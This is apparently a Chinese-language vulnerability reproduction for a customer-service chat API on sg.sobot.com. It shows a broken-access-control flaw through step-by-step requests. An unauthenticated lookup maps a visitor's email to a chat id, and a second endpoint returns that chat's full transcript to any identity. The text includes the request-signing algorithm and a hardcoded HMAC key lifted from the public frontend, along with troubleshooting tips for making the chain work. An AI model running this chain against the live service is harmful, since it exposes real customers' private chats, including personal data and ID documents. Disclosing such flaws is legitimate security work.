最小复现（Python requests，全部 x-www-form-urlencoded；timestamp 为毫秒）

1) 匿名初始化访客身份（uid 可由邮箱推导）
POST https://sg.sobot.com/chat-visit/user/init/v7
  sysNum=<公司id>&partnerId=<email>&email=<email>&language=en
 → 200 {"uid":"<32hex>","cid":"<32hex>","userId":"<32hex>"}
   性质：uid == md5(sysNum + partnerId)（逐字相同，可离线算）

2) 建连（必须，否则发消息报 210029 用户已与客服断开连接）
POST https://sg.sobot.com/chat-web/user/v2/chatconnect
  puid=<email>&uid=<uid>&cid=<cid>&timestamp=<ms>&visitorSign=<HMAC>
 → 200 {"puid":"<32hex>","status":1,"wslink.default":""}

3) 写入唯一标记消息（阳性对照数据）
POST https://sg.sobot.com/chat-web/message/user/v2/send
  puid=<上一步 puid>&cid=<cid>&uid=<uid>
  &content=zzqMARK<ts>&msgType=0&objMsgType=0&msgId=<32hex>
  &timestamp=<ms>&visitorSign=<HMAC>
 → 200 {"retCode":"000000"}

4) 阳性基线：本人读自己 cid
POST https://sg.sobot.com/chat-web/user/v2/getChatDetailByCid
  cid=<cid>&uid=<uid>&timestamp=<ms>&visitorSign=<HMAC>
 → 200 [{"date":"...","content":[...,{"msg":"zzqMARK<ts>","sender":"<uid>","msgId":"<32hex>"}]}]

5) 主判据 · 跨身份读取（cid 不绑定 uid）
POST https://sg.sobot.com/chat-web/user/v2/getChatDetailByCid
  cid=<第1步的 cid>&uid=<第二个自控访客 W 的 uid>&timestamp=<ms>&visitorSign=<HMAC>
 → HTTP 200，返回与第 4 步完全相同的整段会话（含标记串与客服欢迎语）

6) uid 完全不参与校验：把 uid 换成随机 32hex，同一 cid 仍返回同内容

7) 阴性对照（用来排除“接口默认吐数据”）
  a. W 读自己的空 cid（cid_W + uid_W）→ 200 []
  b. 随机 32hex cid + 有效 uid → 200 []
  ⇒ 取数键只有 cid，返回的是真实会话内容

8) 第二腿 · 无鉴权按邮箱取真实 cid
GET https://sg.sobot.com/chat-visit/user/getLastSession?partnerId=<email>&companyId=<公司id>
  （无 Cookie、无签名）
 → 200 {"retCode":"000000","data":{"uid":"<32hex>","hasActiveSession":true,"lastCid":"<32hex>","status":1}}
 随机不存在邮箱 → data.lastCid: null
 ⇒ 第 8 + 第 5 步组成「已知访客邮箱 → 客服聊天全文」完整读取链

签名算法
  msg = path + "".join(t(v) for k in sorted(params + timestamp))
  字符串/数字直拼；嵌套对象内字符串加引号；HMAC-SHA256(key) → hex，字段名 visitorSign
  key = "sobot*&^%$#@!"，硬编码在公开前端 bundle（sobot_pc.bundle.js 中
  hmacKey:{value:"sobot*&^%$#@!",format:"TEXT"}）⇒ 签名不是访问控制手段

失败常见原因
  - 未先 chatconnect 就 send → 210029「用户已与客服断开连接」
  - timestamp 过期/单位错（秒 vs 毫秒）→ 签名或请求被拒
  - partnerId 与 email 不一致 → init 返回的身份与预期不符
  - sysNum（/chat-visit/*）与 companyId（getLastSession）是同一个租户 ID，名字不同，别漏填
  - queryUserCids 对本人 uid 返回 {"cids":[],"status":1}，不能当枚举入口；cid 是 32hex 随机，
    纯枚举不可行，必须先经 getLastSession(邮箱) 或其他途径拿到 cid

局限
  影响面取决于能否拿到访客邮箱（注册/登录/工单/泄露库等）；拿到即读全文，可能含账号、PII、证件。